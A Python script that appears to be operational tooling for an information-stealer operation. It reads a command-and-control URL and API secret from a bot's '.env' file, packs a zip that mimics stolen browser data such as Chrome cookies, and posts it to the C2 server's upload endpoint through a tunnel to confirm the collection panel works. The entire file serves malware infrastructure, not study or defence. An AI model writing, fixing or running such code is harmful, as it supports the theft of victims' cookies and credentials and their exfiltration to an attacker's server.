"""End-to-end check of the panel collector: POST a small zip to /upload.

  python panel_probe.py [--c2 URL] [--build ID] [--size MB]

Reads C2_PUBLIC_URL / API_SECRET straight out of tgbot/.env so the probe uses
exactly what the payloads were built with. Prints the HTTP status and body, so a
403 (wrong secret) is never mistaken for "the tunnel is down".
"""

from __future__ import annotations

import argparse
import io
import json
import os
import sys
import zipfile
from pathlib import Path
from urllib import error, request

ENV = Path(r"C:\Users\дима\Desktop\steal\tgbot\.env")


def env_value(key: str) -> str:
    for raw in ENV.read_bytes().decode("latin1").splitlines():
        line = raw.strip()
        if line.startswith(f"{key}="):
            return line.split("=", 1)[1].strip().strip('"').strip("'")
    return ""


def make_zip(size_mb: int) -> bytes:
    buf = io.BytesIO()
    payload = os.urandom(1024 * 1024)
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as bundle:
        bundle.writestr("browsers/Chrome/Default/cookies.txt", "probe\n")
        for i in range(size_mb):
            bundle.writestr(f"system/filler_{i}.bin", payload)
    return buf.getvalue()


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--c2", default=env_value("C2_PUBLIC_URL"))
    ap.add_argument("--build", default="")
    ap.add_argument("--size", type=int, default=1, help="filler megabytes")
    args = ap.parse_args()

    if not args.c2:
        print("C2_PUBLIC_URL is empty in .env")
        return 2
    secret = env_value("API_SECRET")
    if len(secret) < 16:
        print("API_SECRET missing/short in .env")
        return 2

    blob = make_zip(args.size)
    boundary = "----ollieprobe"
    fields = {
        "api": secret,
        "build": args.build,
        "label": "probe",
        "host": "probe-host",
        "user": "probe",
        "summary": f"probe {len(blob)} bytes",
    }

    body = io.BytesIO()
    for key, value in fields.items():
        body.write(f"--{boundary}\r\n".encode())
        body.write(f'Content-Disposition: form-data; name="{key}"\r\n\r\n'.encode())
        body.write(value.encode() + b"\r\n")
    body.write(f"--{boundary}\r\n".encode())
    body.write(
        b'Content-Disposition: form-data; name="file"; filename="probe.zip"\r\n'
        b"Content-Type: application/octet-stream\r\n\r\n"
    )
    body.write(blob + b"\r\n")
    body.write(f"--{boundary}--\r\n".encode())
    data = body.getvalue()

    url = args.c2.rstrip("/") + "/upload"
    print(f"POST {url}  body={len(data)} bytes")
    req = request.Request(
        url,
        data=data,
        method="POST",
        headers={
            "Content-Type": f"multipart/form-data; boundary={boundary}",
            "X-Pinggy-No-Screen": "true",
        },
    )
    try:
        with request.urlopen(req, timeout=300) as resp:
            print(f"HTTP {resp.status} {resp.read()[:300].decode('utf-8', 'replace')}")
            return 0
    except error.HTTPError as exc:
        print(f"HTTP {exc.code} {exc.read()[:300].decode('utf-8', 'replace')}")
        return 1
    except Exception as exc:  # noqa: BLE001
        print(f"transport failed: {exc}")
        return 1


if __name__ == "__main__":
    raise SystemExit(main())
